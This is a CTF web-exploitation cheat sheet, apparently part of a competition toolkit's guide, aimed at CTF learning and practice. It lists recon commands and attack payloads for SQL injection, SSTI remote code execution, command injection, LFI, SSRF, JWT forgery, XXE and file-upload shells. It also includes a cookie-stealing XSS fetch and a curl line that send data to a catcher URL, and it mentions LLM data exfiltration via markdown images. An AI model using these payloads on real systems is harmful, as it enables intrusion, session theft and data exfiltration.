# Web exploitation

## Recon (5 minutes)

- [ ] View the source: comments, hidden inputs, JS files, API endpoints, source maps (`*.js.map`).
- [ ] Check `/robots.txt`, `/sitemap.xml`, `/.git/`, `/.env`, `/backup.zip`, `/admin`, `/api/`, `/swagger.json`, `/graphql`.
- [ ] Inspect cookies and headers: `Server`, `X-Powered-By`, cookie names (`connect.sid` → Express, `PHPSESSID` → PHP, `session` with dots → Flask).
- [ ] Fingerprint the stack: `whatweb <url>`.
- [ ] If the source is provided, read it first. The bug is almost always in the challenge's own code, not in the framework.

```bash
W=/usr/share/seclists/Discovery/Web-Content/common.txt
gobuster dir -u http://target/ -w $W -x php,txt,bak
ffuf -u http://target/FUZZ -w $W -mc all -fc 404
```

These need SecLists. If **Settings → Toolbox** shows SecLists ❌, rebuild the toolbox with `start.ps1` while online. Brute-forcing is only allowed if the event rules permit scanners. Many CTFs forbid it.

## Bug classes, and the first thing to try for each

| Bug | Quick probe | Notes |
|---|---|---|
| SQL injection | `'`, `' OR 1=1-- -`, `' UNION SELECT NULL-- -` | Count columns with `ORDER BY n`. `sqlmap -u URL --batch` if allowed. |
| NoSQL injection | `{"user":{"$ne":null},"pass":{"$ne":null}}` | MongoDB operators in JSON bodies or `user[$ne]=x`. |
| XSS | `<img src=x onerror=alert(1)>` | Admin-bot challenges: steal the cookie to the [request catcher](#/web). |
| SSTI | `{{7*7}}`, `${7*7}`, `<%= 7*7 %>` | `49` means template injection. Jinja2 RCE: `{{ cycler.__init__.__globals__.os.popen('id').read() }}` |
| Command injection | `;id`, `` `id` ``, `$(id)`, `|id` | Filter bypasses: `${IFS}`, `{cat,/flag}`, quotes inside words (`c'a't`). |
| LFI / path traversal | `../../../../etc/passwd`, `....//`, URL-encoded `%2e%2e%2f` | PHP: `php://filter/convert.base64-encode/resource=index.php` |
| SSRF | `http://127.0.0.1`, `http://169.254.169.254/` | Bypasses: `0`, `127.1`, `[::]`, decimal IP `2130706433`, DNS rebinding. |
| IDOR | Change `id=1` to `id=2` | Also try UUIDs leaked elsewhere, and both GET and POST. |
| JWT | Decode in [Web → JWT](#/web) | `alg:none`, weak HS256 secret (`hashcat -m 16500 jwt.txt $ROCKYOU`), RS256 → HS256 key confusion, `kid` injection. |
| Deserialization | Base64 blobs in cookies, `O:8:"stdClass"` (PHP), `rO0` (Java), `gASV` (Python pickle) | Pickle: craft `__reduce__` to `os.system`. |
| XXE | `<!DOCTYPE x [<!ENTITY e SYSTEM "file:///flag">]>` | SVG and DOCX uploads also parse XML. |
| File upload | `.php`, `.phtml`, `.php5`, `shell.php.jpg`, `Content-Type` swap | Magic bytes + polyglots, `.htaccess` upload. |
| Prototype pollution | `{"__proto__":{"isAdmin":true}}` | Node.js merge/clone functions. |
| Race condition | Send 20 requests in parallel | Coupons, balance transfers, one-time tokens. |

## Request catcher

[Web → Request catcher](#/web) gives you a LAN URL that logs every request. Use it for:

- XSS cookie theft: `<script>fetch('HOOK?c='+document.cookie)</script>`
- Blind SSRF and XXE out-of-band confirmation
- Blind command injection: `curl HOOK/$(whoami)`
- **LLM data exfiltration** through markdown images (see the [AI / LLM guide](#/guides/ai))

Set **Settings → Hub LAN URL** so the hook URL is reachable from a challenge server on the venue network. Do not tunnel it to the internet.

## Flask session cookies

A Flask cookie looks like `eyJ...` or `.eJw...` (zlib-compressed) with two dots. Its payload is readable, but it's signed.

```bash
pip install flask-unsign                                    # needs internet
flask-unsign --decode --cookie '<cookie>'
flask-unsign --unsign --cookie '<cookie>' --wordlist $ROCKYOU --no-literal-eval
flask-unsign --sign --cookie "{'user': 'admin'}" --secret '<found>'
```

## Tips

- Proxy everything through Burp or ZAP on your own laptop. Repeater is your best friend.
- Read the **diff between what the client sends and what the server trusts**: hidden form fields, client-side role checks, price fields.
- Error messages leak stack, paths and query structure. Trigger them on purpose.
